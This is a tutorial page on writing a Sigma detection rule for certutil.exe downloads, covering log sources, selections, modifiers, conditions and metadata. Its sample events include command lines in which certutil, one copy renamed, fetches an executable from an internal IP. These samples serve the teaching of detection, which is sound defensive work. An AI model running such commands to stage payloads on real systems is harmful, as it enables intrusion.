---
icon: rule
title: Your first rule
description: This page explains each part of a rule that detects certutil downloads. Certutil is a signed Windows tool that attackers often use to fetch payloads.
badges: ["windows / process_creation"]
---

```sigma live targets="splunk,esql,kusto@microsoft_xdr"
title: Certutil download
id: 6a1f0d2e-0b9a-4a5e-9d55-2f5c1c3d7e01
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: img and cli
falsepositives:
  - Admin scripts that fetch certificate revocation lists
level: high
tags:
  - attack.command-and-control
  - attack.t1105
```
```json events
[
  {"Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -urlcache -f http://10.0.0.5/a.exe a.exe"},
  {"Image": "C:\\Users\\Public\\cu.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "cu /urlcache /f http://10.0.0.5/a.exe"},
  {"Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -hashfile setup.msi SHA256"}
]
```

<Steps>

### logsource: the kind of log

```yaml
logsource:
  product: windows
  category: process_creation
```

`category` names a kind of event. Sysmon event 1, Security 4688 and Defender's `DeviceProcessEvents` are all `process_creation`. The [pipeline](/docs/splunk/windows) for your SIEM turns this into an index, table or stream. Use the [standard log sources](https://sigmahq.io/docs/basics/log-sources.html); custom ones won't map.

### Selections: a map is AND, a list is OR

```yaml
img:
  - Image|endswith: '\certutil.exe'   # either this
  - OriginalFileName: CertUtil.exe    # or this
```

Keys in one map must all match. Items in a list need one match. `img` matches the real binary and a renamed copy, because `OriginalFileName` comes from the file's PE header and survives a rename. The second event above is a renamed copy.

### Modifiers: how values compare

| Modifier | Matches | Example |
|---|---|---|
| `contains` | anywhere | `CommandLine\|contains: 'urlcache'` |
| `startswith` / `endswith` | at an edge | `Image\|endswith: '\certutil.exe'` |
| `all` | every list value, not any | `CommandLine\|contains\|all: [' -enc', 'bypass']` |
| `windash` | `-`, `/` and Unicode dashes | `-urlcache`, `/urlcache` |
| `re` | a regular expression | `CommandLine\|re: '\s-e(nc)?\s'` |
| `cidr` | an IP range | `DestinationIp\|cidr: 10.0.0.0/8` |

Matching is case-insensitive unless you add `cased`. Some backends break that promise; the [SQLite](/docs/sqlite) and [Elastic](/docs/elastic) tracks show where.

### condition: combine selections

```yaml
condition: img and cli
```

Use `1 of img*` or `all of cli*` when you have several. `not` excludes: `selection and not filter`.

### Metadata

| Field | Why |
|---|---|
| `id` | A UUID. Tuning, suppressions and tickets point at it. Never reuse one. |
| `level` | Routes the alert. `high` and `critical` should page someone. |
| `tags` | [ATT&CK](https://attack.mitre.org/techniques/T1105/) technique IDs. Coverage maps read these. |
| `falsepositives` | What the on-call analyst checks first. |

</Steps>

> [!TIP] Remove a modifier and watch the events
> Delete `|windash` from the live rule. The renamed copy stops matching, because it uses `/urlcache`.

## Next

<Cards>
<Card title="Test before you ship" icon="test" href="/docs/testing">Add a false positive to the tests and filter it out.</Card>
<Card title="Pick your SIEM" icon="hunt" href="/docs#pick-your-siem">See what changes when this rule runs on your platform.</Card>
</Cards>

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma conditions](https://sigmahq.io/docs/basics/conditions.html)
- [Sigma log sources](https://sigmahq.io/docs/basics/log-sources.html)
- [LOLBAS: Certutil](https://lolbas-project.github.io/lolbas/Binaries/Certutil/)
- [ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
